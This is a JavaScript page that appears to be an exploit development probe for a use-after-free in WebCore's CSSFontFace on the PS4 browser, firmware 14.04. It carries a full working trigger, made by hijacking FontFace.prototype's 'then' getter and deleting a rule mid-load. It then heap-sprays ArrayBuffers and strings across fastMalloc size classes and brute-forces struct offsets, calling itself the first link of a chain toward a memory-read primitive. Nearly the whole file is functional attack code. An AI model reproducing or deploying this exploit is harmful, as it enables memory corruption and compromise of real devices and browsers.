/* cssfontface 14.04 -- UAF reachability probe.

   The chain's first link is a use-after-free on WebCore::CSSFontFace. A style
   rule is inserted, instanced, then deleted while FontFaceSet::load is still
   walking its matchingFaces array with a raw pointer. That pointer is reclaimed
   with ArrayBuffers sized to CSSFontFace, and the struct the engine keeps
   reading is now attacker bytes.

   The read primitive needs five numbers. Four are struct offsets that have not
   moved since 6.00. Two are near the edge: sizeof (0xb8 from 9.00) and m_status
   (0x7a from 10.00). This page measures both on the console, with no kernel
   read and no constants table.

   Size search: fastMalloc keeps one free list per size class, so the freed
   chunk is only reachable by an allocation of its own class. Allocating a few
   buffers of every candidate size inside a single trigger means the matching
   class's first allocation takes the freed chunk. One attempt covers 28 sizes.

   Memory note: a failed attempt leaves document.fonts.load unsettled, and the
   promise retains the FontFaceSet and every rule it walked. Script cannot
   cancel it. The PS4 browser does not hand a document's memory back on
   navigation either, so the budget is attempts, not pages: keep the run under
   a dozen triggers per document. */
(function () {
  "use strict";

  var logEl = document.getElementById("log");
  var statusEl = document.getElementById("status");
  var resultsEl = document.getElementById("results");

  var lines = [];

  function log(msg) {
    lines.push(msg);
    if (logEl) {
      logEl.textContent = lines.join("\n");
      logEl.scrollTop = logEl.scrollHeight;
    }
  }

  /* Progress marker. The tab title is the only channel that survives a hung
     page: writing the <pre> forces layout, which is exactly what we cannot do
     inside the then getter. The title costs nothing and the browser chrome
     shows it even when the document stops responding. */
  function step(msg) {
    lines.push(msg);
    try { document.title = String(msg).replace(/^\s+/, ""); } catch (e) { /* ignore */ }
  }

  function say(msg, cls) {
    if (!statusEl) return;
    statusEl.className = cls || "";
    statusEl.textContent = msg;
  }

  function withTimeout(promise, ms, label) {
    return new Promise(function (resolve) {
      var done = false;
      var timer = setTimeout(function () {
        if (!done) {
          done = true;
          resolve({ ok: false, timedOut: true, error: label });
        }
      }, ms);
      promise.then(function (value) {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve({ ok: true, value: value });
      }, function (error) {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve({ ok: false, error: String(error && error.message ? error.message : error) });
      });
    });
  }

  var Q = new URLSearchParams(location.search);

  function hexArg(name, fallback) {
    var v = Q.get(name);
    if (v === null) return fallback;
    var n = parseInt(v, 16);
    return isNaN(n) ? fallback : n;
  }

  function intArg(name, fallback) {
    var v = Q.get(name);
    if (v === null) return fallback;
    var n = parseInt(v, 10);
    return isNaN(n) ? fallback : n;
  }

  /* Rules inserted around the UAF rule. They shape the rule array and keep the
     allocator busy; they are not the payload. */
  var FILLER_RULES = intArg("fill", 0x10);
  var PER_SIZE = intArg("per", 1);
  var ROUNDS = intArg("rounds", 1);

  var UAF_RULE =
    "@font-face { font-family: b; src: url(nonexistent-font.woff); unicode-range: U+0042; }";

  /* fastMalloc rounds to 16-byte classes, so a struct of 0xbc is reached by an
     ArrayBuffer of either 0xb8 or 0xc0. step 8 across a narrow band is enough.
     CSSFontFace was 0x128 at 6.00 and 0xb8 from 9.00 on, so the band starts
     below 0xb8 and walks up. */
  var SETS = {
    1: [0x90, 0x98, 0xa0, 0xa8, 0xb0, 0xb8, 0xc0, 0xc8, 0xd0],
    2: [0xd8, 0xe0, 0xe8, 0xf0, 0xf8, 0x100, 0x108, 0x110, 0x118],
    3: [0x120, 0x130, 0x140, 0x150, 0x160, 0x180, 0x1a0, 0x200, 0x280]
  };

  /* the 27 classes that completed a full run on 14.04. wider ranges died
     inside fonts.load before printing a line, so the range stays where the
     hardware already carried it. */
  var MIX = SETS[1].concat(SETS[2]).concat(SETS[3]);

  var STATUSES = [0x7a, 0x78, 0x80, 0x70, 0x60, 0xa8, 0x120];
  var FAMILIES = ["Helvetica", "Arial", "Sans Serif", "sans-serif", "Times New Roman"];

  var STORE_RUNS = "uaf1404-runs";

  function readRuns() {
    try {
      var raw = localStorage.getItem(STORE_RUNS);
      return raw ? JSON.parse(raw) : {};
    } catch (e) {
      return {};
    }
  }

  function writeRuns(map) {
    try {
      localStorage.setItem(STORE_RUNS, JSON.stringify(map));
    } catch (e) { /* quota or blocked */ }
  }

  function saveRun(key, report) {
    var map = readRuns();
    map[key] = report;
    writeRuns(map);
  }

  function stage0() {
    var caps = [];
    caps.push(["FontFace", typeof FontFace]);
    caps.push(["document.fonts", typeof document.fonts]);
    caps.push(["fonts.load", document.fonts && typeof document.fonts.load]);
    caps.push(["fonts.clear", document.fonts && typeof document.fonts.clear]);
    caps.push(["Uint8Array", typeof Uint8Array]);
    caps.push(["localStorage", typeof localStorage]);
    caps.push(["BigInt", typeof BigInt]);

    try {
      var s = document.createElement("style");
      document.head.appendChild(s);
      s.sheet.insertRule("@font-face { font-family: p; src: local(Arial); }", 0);
      caps.push(["insertRule", "ok, cssRules=" + s.sheet.cssRules.length]);
      caps.push(["cssText", String(s.sheet.cssRules[0].cssText.indexOf("font-face") !== -1)]);
      s.sheet.deleteRule(0);
      document.head.removeChild(s);
    } catch (e) {
      caps.push(["insertRule", "threw: " + e.message]);
    }

    return caps;
  }

  /* A must resolve, or the thenable getter never fires and nothing is freed.
     The reference rule uses local(Helvetica). Ask the engine first. */
  async function probeFamily(family, timeoutMs) {
    var ff = null;
    try {
      ff = new FontFace("probe-" + family.replace(/\W/g, ""), "local(" + family + ")");
      document.fonts.add(ff);
      var r = await withTimeout(document.fonts.load("1em " + ff.family, "A"), timeoutMs, "family");
      var n = r.ok ? r.value.length : 0;
      if (r.ok) r.value.length = 0;
      return { family: family, ok: r.ok && n > 0, count: n, error: r.error || null };
    } catch (e) {
      return { family: family, ok: false, count: 0, error: String(e.message || e) };
    } finally {
      if (ff) {
        try { document.fonts.delete(ff); } catch (e) { /* gone */ }
      }
    }
  }

  function sumPlan(plan) {
    var n = 0;
    for (var i = 0; i < plan.length; i++) n += plan[i].count;
    return n;
  }

  /* Offsets where m_status has lived across the firmware line: 0x7a from
     10.00, 0x82 from 9.00, plus a few nearby in case 14.04 moved it again.
     All of them are written in every fabricated struct at once -- a wrong
     guess costs one byte in a field nobody dereferences, a right guess is
     the load resolving. */
  var STATUS_CANDS = [0x72, 0x7a, 0x82, 0x8a, 0x92, 0x9a];

  /* Build a string whose backing store is exactly `size` bytes of controlled
     data. A JS string is the one fastMalloc allocation with byte-level
     control that is not an ArrayBuffer: LChar data is allocated by
     StringImpl with fastMalloc, the same allocator CSSFontFace comes from,
     which is the whole point of trying it. */
  function makeBlob(size) {
    var bytes = new Uint8Array(size);
    var i;
    for (i = 0; i < 4 && i < size; i++) bytes[i] = 3;
    if (size > 12) bytes[8] = 1;
    for (i = 0; i < STATUS_CANDS.length; i++) {
      if (STATUS_CANDS[i] < size) bytes[STATUS_CANDS[i]] = 3;
    }
    var s = "";
    for (i = 0; i < size; i++) s += String.fromCharCode(bytes[i]);
    s.charCodeAt(0); /* flatten: the rope has to become one LChar buffer */
    return s;
  }

  /* One trigger, many sizes. plan is [{size, count}]. The freed CSSFontFace is
     reclaimed by whichever allocation lands in its size class; every sprayed
     buffer carries the same header, so the scan only has to find the buffer
     whose refcount at offset 8 is no longer 1.

     deleteFillers matters more than it looks. Upstream inserts 0xb0 filler
     rules, then deletes every one of them before spraying, which frees 0xb0
     chunks of the same size class and buries the UAF chunk under them -- that
     is why upstream sprays exactly 0xb0 ArrayBuffers, one per hole. Delete
     nothing and the UAF chunk is the only free chunk of its class, so the
     first allocation of that class takes it. */
  async function attemptPlan(plan, statusOff, timeoutMs, family, deleteFillers, scatter, lazy, op, suffix) {
    var t0 = Date.now();
    var slots = [];
    var fired = false;
    var firedError = null;
    var style = null;
    var A = null;
    var fam = family || "Helvetica";
    var sprayRule = "@font-face { font-family: spray; src: local(" + fam +
      " Bold); unicode-range: U+0043; }";
    /* a fresh dead URL per attempt. reusing one URL means the second attempt
       reads the first attempt's cached failure and settles in 12ms, which is
       exactly the confound this run exists to remove. */
    var uafRule = "@font-face { font-family: b; src: url(missing-" +
      (suffix || "0") + ".woff); unicode-range: U+0042; }";

    var hadThen = Object.prototype.hasOwnProperty.call(FontFace.prototype, "then");
    var oldThen = hadThen ? Object.getOwnPropertyDescriptor(FontFace.prototype, "then") : null;

    try {
      if (!lazy) {
        A = new FontFace("a", "local(" + fam + ")", { unicodeRange: "U+0041" });
        document.fonts.add(A);
        void A.loaded;
      }

      step("0a style");
      style = document.createElement("style");
      document.head.appendChild(style);

      var i;
      for (i = 0; i < FILLER_RULES / 2; i++) {
        style.sheet.insertRule(sprayRule, style.sheet.cssRules.length);
      }
      var uafIndex = style.sheet.cssRules.length;
      style.sheet.insertRule(uafRule, style.sheet.cssRules.length);
      for (i = FILLER_RULES / 2; i < FILLER_RULES; i++) {
        style.sheet.insertRule(sprayRule, style.sheet.cssRules.length);
      }

      step("0b layout");
      void document.body.offsetTop;

      step("1 trigger");

      Object.defineProperty(FontFace.prototype, "then", {
        configurable: true,
        get: function () {
          /* upstream fires this on A, the JS face, and frees B while the set is
             paused waiting for A. that only works if the set collected B into
             matchingFaces before awaiting A. firing it on B instead makes the
             ordering irrelevant: the set is holding B when it asks B for its
             then property, so the raw pointer is already in the array. */
          var target = false;
          try {
            target = lazy ? String(this.family) === "b" : this === A;
          } catch (e) {
            target = false;
          }
          if (target && !fired) {
            fired = true;
            step("2 getter");
            try {
              if (op === "noop") {
                /* control: the getter fires, the rule stays. same page, same
                   URL class, same wait. if this settles and the delete does
                   not, the delete is the cause and the fetch is exonerated. */
                step("3 kept");
              } else {
              style.sheet.deleteRule(uafIndex);
              void document.body.offsetTop;
              step("3 freed");
              }

              if (deleteFillers) {
                for (var j = style.sheet.cssRules.length - 1; j >= 0; j--) {
                  if (style.sheet.cssRules[j].cssText.indexOf("spray") !== -1) {
                    style.sheet.deleteRule(j);
                  }
                }
                void document.body.offsetTop;
              }

              if (op === "refont") {
                /* the chunk was freed during the recalc above. put a real
                   CSSFontFace back in the same instant: a new rule for the
                   same family, local source, same unicode range. if the load
                   settles now, the freed chunk is reachable by a fresh rule
                   allocation and the class is whatever CSSFontFace uses. if
                   it still hangs, the engine never handed the chunk back. */
                step("4 refont");
                style.sheet.insertRule("@font-face { font-family: b; src: local(" +
                  fam + "); unicode-range: U+0042; }", style.sheet.cssRules.length);
                void document.body.offsetTop;
              } else if (op === "strings") {
                step("4 strings");
                for (var si = 0; si < plan.length; si++) {
                  for (var sc = 0; sc < plan[si].count; sc++) {
                    slots.push({ str: makeBlob(plan[si].size), size: plan[si].size });
                  }
                }
              } else if (op === "noop" || op === "deleteOnly") {
                step("4 skip " + (op === "noop" ? "kept" : "nospray"));
              } else {
              step("4 spray");
              for (var pi = 0; pi < plan.length; pi++) {
                var size = plan[pi].size;
                for (var c = 0; c < plan[pi].count; c++) {
                  var ab = new ArrayBuffer(size);
                  var dv = new DataView(ab);
                  /* every buffer carries a different refcount tag, so when the
                     engine refs the freed struct the scan says which slot --
                     and therefore which size class -- took it. */
                  var tag = 0x1000 + slots.length;
                  if (scatter) {
                    new Uint8Array(ab).fill(3);
                  } else if (statusOff + 4 <= size) {
                    dv.setUint32(statusOff, 0x03030303, true);
                  }
                  dv.setUint32(8, tag, true);
                  slots.push({ buf: ab, size: size, tag: tag });
                }
              }
              }
            } catch (e) {
              firedError = String(e && e.message ? e.message : e);
            }
          }
          return undefined;
        }
      });

      step("5 load");
      var spec = lazy ? "1em b" : "1em a, b";
      var text = lazy ? "B" : "AB";
      var loaded = await withTimeout(document.fonts.load(spec, text), timeoutMs, "fonts.load");
      step("6 " + (loaded.timedOut ? "timeout" : loaded.ok ? "ok" : "reject") + " " + slots.length);

      if (hadThen) {
        try { Object.defineProperty(FontFace.prototype, "then", oldThen); } catch (e) { /* ignore */ }
      } else {
        try { delete FontFace.prototype.then; } catch (e) { /* non-configurable */ }
      }

      var fonts = loaded.ok ? loaded.value : null;
      var report = {
        plan: plan.map(function (p) { return p.size; }),
        count: sumPlan(plan),
        statusOff: statusOff,
        free: !!deleteFillers,
        scatter: !!scatter,
        lazy: !!lazy,
        op: op || "full",
        url: "missing-" + (suffix || "0") + ".woff",
        fired: fired,
        firedError: firedError,
        timedOut: !!loaded.timedOut,
        loadError: loaded.error || null,
        fontCount: fonts ? fonts.length : -1,
        unicodeRanges: [],
        hits: [],
        ms: Date.now() - t0
      };

      if (fonts) {
        for (var fi = 0; fi < fonts.length; fi++) {
          var ur = null;
          try { ur = fonts[fi].unicodeRange; } catch (e) { ur = "<threw>"; }
          report.unicodeRanges.push(String(ur));
        }
      }

      /* Even when the load never settles, the FontFaceSet still holds the faces
         the load walked. A face whose unicodeRange reads back as the default
         U+0-10FFFF had its backing struct zeroed by the spray -- which means
         the free happened and the reclaim landed, whatever the status byte
         says. This is the difference between "wrong size" and "no bug". */
      report.faces = [];
      report.urDefault = false;
      try {
        if (document.fonts && typeof document.fonts.values === "function") {
          var it = document.fonts.values();
          for (var f = it.next(); !f.done; f = it.next()) {
            var face = f.value;
            var faceUr = "";
            try { faceUr = String(face.unicodeRange); } catch (e) { faceUr = "<threw>"; }
            if (faceUr === "U+0-10FFFF") report.urDefault = true;
            if (report.faces.length < 64) {
              report.faces.push({
                family: String(face.family),
                status: String(face.status),
                ur: faceUr
              });
            }
          }
        }
      } catch (e) {
        report.faces.push({ family: "<enumerate threw>", status: "", ur: "" });
      }

      report.alloc = slots.length;
      for (var si = 0; si < slots.length; si++) {
        if (!slots[si].buf) continue;
        var view = new DataView(slots[si].buf);
        var rc = view.getUint32(8, true);
        if (rc !== slots[si].tag) {
          report.hits.push({ size: slots[si].size, refcount: rc, slot: si });
        }
      }

      if (fonts) {
        try { fonts.length = 0; } catch (e) { /* frozen on some builds */ }
      }

      return report;
    } finally {
      if (A) {
        try { document.fonts.delete(A); } catch (e) { /* gone */ }
      }
      if (style && style.parentNode) {
        style.parentNode.removeChild(style);
      }
      slots.length = 0;
      if (document.fonts && typeof document.fonts.clear === "function") {
        try { document.fonts.clear(); } catch (e) { /* not supported */ }
      }
    }
  }

  function planOf(sizes, count) {
    var n = count || PER_SIZE;
    var plan = [];
    for (var i = 0; i < sizes.length; i++) plan.push({ size: sizes[i], count: n });
    return plan;
  }

  function oneLine(r) {
    var s = "sizes=" + r.plan.length + " bufs=" + r.count +
      " free=" + (r.free ? "fillers" : "none") +
      " mode=" + r.op + " alloc=" + r.alloc +
      " status=0x" + r.statusOff.toString(16) +
      " fired=" + r.fired + " fonts=" + r.fontCount;
    if (r.timedOut) s += " TIMEOUT";
    if (r.loadError) s += " ERR";
    if (r.firedError) s += " SPRAYERR";
    s += " hits=" + r.hits.length;
    if (r.hits.length) {
      s += " [" + r.hits.map(function (x) {
        return "0x" + x.size.toString(16) + ":" + x.refcount;
      }).join(" ") + "]";
    }
    if (r.unicodeRanges.length) s += " ur=[" + r.unicodeRanges.join(",") + "]";
    if (r.urDefault) s += " ZEROED=yes";
    s += " faces=" + r.faces.length;
    s += " " + r.ms + "ms";
    return s;
  }

  function isWin(r) {
    for (var i = 0; i < r.unicodeRanges.length; i++) {
      if (r.unicodeRanges[i] === "U+0-10FFFF") {
        return r.fontCount === 2;
      }
    }
    return false;
  }

  function bestHit(r) {
    if (!r.hits.length) return null;
    var best = r.hits[0];
    for (var i = 1; i < r.hits.length; i++) {
      if (r.hits[i].refcount > best.refcount) best = r.hits[i];
    }
    return best;
  }

  async function resolveFamily(timeoutMs) {
    log("=== stage 0b: which local families resolve ===");
    var picked = null;
    var forced = Q.get("family");
    var probes;
    if (forced) {
      probes = [forced];
    } else {
      /* the reference rule is local(Helvetica), and 14.04 resolves it. try that
         one alone first: every failed probe is a load this browser has to pay
         for, and the page budget is measured in loads, not bytes. */
      probes = ["Helvetica"].concat(FAMILIES.filter(function (f) { return f !== "Helvetica"; }));
    }
    for (var i = 0; i < probes.length; i++) {
      var pr = await probeFamily(probes[i], Math.min(timeoutMs, 1500));
      log("  " + pr.family + ": " +
        (pr.ok ? "resolves, " + pr.count + " face(s)" : "no (" + (pr.error || "0 faces") + ")"));
      if (pr.ok) {
        picked = pr.family;
        break;
      }
    }
    return picked;
  }

  function reportCaps() {
    var caps = stage0();
    var broken = false;
    for (var i = 0; i < caps.length; i++) {
      log("  " + caps[i][0] + ": " + caps[i][1]);
      if (caps[i][0] === "insertRule" && String(caps[i][1]).indexOf("ok") !== 0) broken = true;
    }
    return broken;
  }

  function faceLines(r) {
    var out = [];
    var spray = 0;
    for (var i = 0; i < r.faces.length; i++) {
      var f = r.faces[i];
      if (f.family === "spray") { spray++; continue; }
      out.push("      face " + f.family + " | " + f.status + " | " + f.ur);
    }
    if (spray) out.push("      spray faces still in set: " + spray);
    if (out.length === 0) out.push("      face list empty");
    return out;
  }

  /* the whole size search, one page, no navigation */
  var RUN = false;

  async function runMixed() {
    var timeoutMs = intArg("stimeout", 6000);
    var status = hexArg("status", 0x7a);

    /* a second press in the same document stacks another leak on top of the
       first, and the browser cannot take the pile. one run per page load. */
    if (RUN) {
      log("");
      log("this document already ran. reload the page before running again --");
      log("every run leaves one unsettled load behind and they do not free.");
      say("reload first", "bad");
      return;
    }
    RUN = true;

    if (reportCaps()) {
      say("stylesheet broken", "bad");
      return;
    }
    log("");

    var fam = await resolveFamily(timeoutMs);
    if (fam === null) {
      log("  -> no local family resolved. A cannot load, the getter cannot fire.");
      say("no local font", "bad");
      return;
    }
    log("  -> " + fam);
    log("");
    log("=== mixed sweep: " + MIX.length + " sizes, status=0x" + status.toString(16) + " ===");
    log("  dig=" + intArg("dig", 1) + " deep=" + intArg("deep", 24) +
      " rounds=" + intArg("rounds", 2) + " fill=" + FILLER_RULES + " wait=" + timeoutMs + "ms");

    var steps = [
      /* THE ALLOCATOR QUESTION. the control settled at 99ms and the same
         trigger with one deleteRule hung for 15s, so the face is freed and
         the load is reading dead memory. the only open question is where that
         chunk went. this round puts a real CSSFontFace back into the same
         instant: delete B, then immediately insert a fresh local rule for the
         same family and recalc. if the load settles, the chunk is reachable
         by rule allocation and is therefore in fastMalloc exactly as expected.
         if it still hangs, the free list never gave the chunk back and the
         spray is not the problem. */
      { free: false, per: 0, scatter: false, lazy: false, op: "refont", url: "4",
        label: "delete + new rule, no spray" },
      /* THE CHANNEL. same trigger, but the reclaim comes from JS strings
         instead of ArrayBuffers. LChar string data is allocated by StringImpl
         with fastMalloc -- the same allocator CSSFontFace lives in -- while
         ArrayBuffer data goes through bmalloc. every string is zeros with the
         status byte written at six candidate offsets at once, so a wrong
         offset guess costs one harmless byte. */
      { free: false, per: intArg("dig", 1), scatter: false, lazy: false, op: "strings", url: "5",
        label: "delete + string spray, 1 per class" },
      /* control for the same page, cheap. */
      { free: false, per: 0, scatter: false, lazy: false, op: "deleteOnly", url: "6",
        label: "delete only, no spray" }
    ];
    var rounds = Math.max(1, Math.min(steps.length, intArg("rounds", 2)));

    var hit = null;
    var control = null;
    for (var round = 0; round < rounds; round++) {
      var step = steps[round];
      log("  round " + (round + 1) + ": " + step.label +
        ", " + step.per + " per size = " + (MIX.length * step.per) + " buffers, " +
        Math.round(MIX.length * step.per * 0.28) + " KB");
      var plan = step.per > 0 ? planOf(MIX, step.per) : [];
      var r = await attemptPlan(plan, status, timeoutMs, fam, step.free, step.scatter, step.lazy, step.op, step.url);
      saveRun("mix-" + round, r);
      log("    " + oneLine(r));
      var fl = faceLines(r);
      for (var li = 0; li < fl.length; li++) log(fl[li]);
      if (r.hits.length) {
        hit = bestHit(r);
        break;
      }
      if (r.urDefault) {
        log("    ^ a face reads U+0-10FFFF: the backing struct IS being written.");
        log("      the free happened, the size is right, status is wrong.");
        break;
      }
      if (r.fontCount === 2) {
        log("    RECLAIM. the load resolved with two faces: the dangling pointer");
        log("    is reading our allocation. unicodeRange below names the object.");
        break;
      }
      if (round === 0) {
        if (r.timedOut) {
          log("    the fresh rule did NOT take the chunk. the free list never");
          log("    handed it back, so no spray of any size can take it either.");
        } else {
          log("    the fresh rule took the chunk: the load settled. the chunk is");
          log("    reusable by rule allocation, so the class is CSSFontFace's and");
          log("    the miss was the ArrayBuffer allocator. string round next.");
        }
      }
    }

    if (hit === null) {
      log("");
      log("=== no reclaim in any size class tried ===");
      say("no reclaim", "bad");
      return;
    }

    log("");
    log("=== size 0x" + hit.size.toString(16) + " reclaims, sweeping m_status ===");
    var win = null;
    var single = planOf([hit.size]);
    var cand = Math.min(STATUSES.length, intArg("cand", 4));
    for (var st = 0; st < cand; st++) {
      var r2 = await attemptPlan(single, STATUSES[st], Math.max(timeoutMs, 1500), fam, step.free, false, step.lazy);
      saveRun("st-0x" + STATUSES[st].toString(16), r2);
      log("  status 0x" + STATUSES[st].toString(16) + ": " + oneLine(r2));
      if (isWin(r2)) {
        win = r2;
        break;
      }
    }

    log("");
    if (win !== null) {
      log("=== UAF ACHIEVED ON THIS BUILD ===");
      log("  sizeof   = 0x" + hit.size.toString(16));
      log("  m_status = 0x" + win.statusOff.toString(16));
      say("UAF ACHIEVED", "ok");
      return;
    }
    log("=== sizeof = 0x" + hit.size.toString(16) + ", m_status not found ===");
    log("    next: ?single=0x" + hit.size.toString(16) + "&status=<candidate>");
    say("sizeof 0x" + hit.size.toString(16), "run");
  }

  /* one band from SETS, for when the mixed run has to be stepped manually */
  async function runBand(band) {
    var timeoutMs = intArg("stimeout", 1200);
    var status = hexArg("status", 0x7a);
    if (RUN) {
      log("");
      log("this document already ran. reload the page before running again.");
      say("reload first", "bad");
      return;
    }
    RUN = true;
    if (reportCaps()) {
      say("stylesheet broken", "bad");
      return;
    }
    log("");
    var fam = await resolveFamily(timeoutMs);
    if (fam === null) {
      say("no local font", "bad");
      return;
    }
    log("  -> " + fam);
    log("");

    var sizes = SETS[band];
    log("=== band " + band + ": " + sizes.length + " sizes ===");
    var r = await attemptPlan(planOf(sizes), status, timeoutMs, fam, Q.get("free") === "all");
    saveRun("band-" + band, r);
    log("  " + oneLine(r));
    if (!r.hits.length) {
      log("  no reclaim in this band");
      say("no reclaim in band " + band, "bad");
      return;
    }
    var hit = bestHit(r);
    say("sizeof 0x" + hit.size.toString(16), "ok");
    log("  reclaim at 0x" + hit.size.toString(16) + ", refcount " + hit.refcount);
  }

  /* single size, single status: the confirmation run */
  async function runSingle() {
    var size = hexArg("single", hexArg("size", 0xb8));
    var status = hexArg("status", 0x7a);
    var timeoutMs = intArg("timeout", 2000);
    var famArg = Q.get("family") || null;

    if (RUN) {
      log("");
      log("this document already ran. reload the page before running again.");
      say("reload first", "bad");
      return;
    }
    RUN = true;
    if (reportCaps()) {
      say("stylesheet broken", "bad");
      return;
    }
    log("");

    var picked = await resolveFamily(timeoutMs);
    if (picked === null) {
      say("no local font", "bad");
      return;
    }
    if (famArg) picked = famArg;
    log("  -> " + picked);
    log("");

    var r = await attemptPlan(planOf([size]), status, timeoutMs, picked, Q.get("free") === "all");
    saveRun("single-0x" + size.toString(16), r);
    log("  " + oneLine(r));
    log("");

    if (isWin(r)) {
      log("=== UAF ACHIEVED ===");
      say("UAF ACHIEVED", "ok");
    } else if (r.hits.length) {
      log("=== reclaim at 0x" + size.toString(16) + ", status wrong ===");
      say("size 0x" + size.toString(16) + ", status unknown", "run");
    } else {
      log("=== no reclaim at 0x" + size.toString(16) + " ===");
      say("no reclaim", "bad");
    }
  }

  function finish() {
    var map = readRuns();
    var keys = Object.keys(map);
    log("=== stored runs: " + keys.length + " ===");
    var rows = [];
    for (var i = 0; i < keys.length; i++) {
      rows.push(keys[i] + "  " + oneLine(map[keys[i]]));
    }
    for (var j = 0; j < rows.length; j++) log("  " + rows[j]);
    if (resultsEl) resultsEl.textContent = rows.join("\n");
    say(keys.length + " runs stored", "");
  }

  function boot() {
    var mode = Q.get("mode");
    var go = Q.get("go");

    /* no UI. the page starts its own run on load; the log is the only output.
       ?report=1 still reads back the store, ?go=1|2|3 still forces a band and
       ?single=0xNN still forces one size, all without a button to press. */
    if (Q.get("report") === "1" || mode === "report") {
      say("report", "");
      finish();
      return;
    }

    if (go !== null && Object.prototype.hasOwnProperty.call(SETS, go)) {
      say("band " + go, "run");
      runBand(go);
      return;
    }

    if (Q.get("single") !== null || Q.get("size") !== null || mode === "single") {
      say("running", "run");
      runSingle();
      return;
    }

    say("sweeping", "run");
    runMixed();
  }

  window.uaf1404 = {
    run: function () {
      lines.length = 0;
      say("running", "run");
      runSingle();
    },
    mixed: function () {
      lines.length = 0;
      say("running", "run");
      runMixed();
    },
    attempt: attemptPlan,
    dump: function () { return readRuns(); },
    runs: readRuns
  };

  boot();
})();
